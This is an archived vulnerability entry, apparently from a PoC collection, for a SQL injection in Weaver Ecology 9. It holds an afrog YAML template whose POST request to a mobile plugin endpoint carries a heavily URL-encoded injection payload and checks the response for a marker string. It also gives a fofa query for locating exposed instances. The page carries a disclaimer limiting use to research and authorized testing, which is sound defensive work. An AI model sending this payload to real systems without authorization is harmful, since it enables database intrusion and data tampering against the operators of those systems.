---
title: 'ecology-v9-sqli: Ecology 9 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ecology 9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-v9-sqli.yaml
biupoc_url: https://poc.biu.life/ti/X6ByUMsYQQ7TH27dYeXeviscePAc6nN0wfm27yqbZcZXuxum-I5BhIOB9tvu6DF_foXijhGom4Mskq6s4Do
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://github.com/advisories/GHSA-rf66-cpg6-q99p
- https://github.com/myh0st/scripts/blob/master/ecology-v9-sqli.py
- https://vuldb.com/vuln/285230
- https://gist.github.com/CoinIsMoney/8ca1f2bf2e0399724c698327f2da8579
- https://github.com/stuven1989/TemporaryGuild/blob/main/files/exp-eng4.pdf
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-flaw-found-in-e-cology-rce-possible-3k75
---

# ecology-v9-sqli: Ecology 9 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X6ByUMsYQQ7TH27dYeXeviscePAc6nN0wfm27yqbZcZXuxum-I5BhIOB9tvu6DF_foXijhGom4Mskq6s4Do) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ecology 9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology 9 contains a SQL injection vulnerability via a POST request. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.fofa: app="泛微-协同商务系统"

## PoC

```yaml
id: ecology-v9-sqli

info:
  name: Ecology 9 - SQL Injection
  author: ritikchaddha
  severity: critical
  verified: true
  description: |-
    Ecology 9 contains a SQL injection vulnerability via a POST request. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
    fofa: app="泛微-协同商务系统"
  reference:
    - https://mp.weixin.qq.com/s/9-XdgDkZObvQpmujOiC5Ug
  tags: ecology,sqli
  created: 2023/10/25

rules:
  r0:
    request:
      method: POST
      path: /mobile/%20/plugin/browser.jsp
      headers:
        Cookie: ecology_JSessionid=aaaDJa14QSGzJhpHl4Vsy; JSESSIONID=aaaDJa14QSGzJhpHl4Vsy; __randcode__=28dec942-50d2-486e-8661-3e613f71028a
      body: |
        isDis=1&browserTypeId=269&keyword=%25%32%35%25%33%36%25%33%31%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%35%25%32%35%25%33%36%25%36%35%25%32%35%25%33%36%25%33%39%25%32%35%25%33%36%25%36%36%25%32%35%25%33%36%25%36%35%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%36%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%33%25%33%31%25%32%35%25%33%32%25%36%33%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%38%25%32%35%25%33%37%25%33%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%36%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%32%25%33%37%25%32%35%25%33%35%25%33%33%25%32%35%25%33%35%25%33%31%25%32%35%25%33%34%25%36%33%25%32%35%25%33%35%25%36%36%25%32%35%25%33%34%25%33%35%25%32%35%25%33%35%25%33%38%25%32%35%25%33%34%25%33%39%25%32%35%25%33%35%25%33%33%25%32%35%25%33%35%25%33%34%25%32%35%25%33%35%25%33%33%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%39%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%37
    expression: response.status == 200 && response.body.bcontains(b'"SQL_EXISTS')
expression: r0()
```

独立文件：[`pocs/2025/2025_ecology-v9-sqli-ecology-9-sql-injection.yaml`](../../pocs/2025/2025_ecology-v9-sqli-ecology-9-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-v9-sqli.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://github.com/advisories/GHSA-rf66-cpg6-q99p
- https://github.com/myh0st/scripts/blob/master/ecology-v9-sqli.py
- https://vuldb.com/vuln/285230
- https://gist.github.com/CoinIsMoney/8ca1f2bf2e0399724c698327f2da8579
- https://github.com/stuven1989/TemporaryGuild/blob/main/files/exp-eng4.pdf
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-flaw-found-in-e-cology-rce-possible-3k75
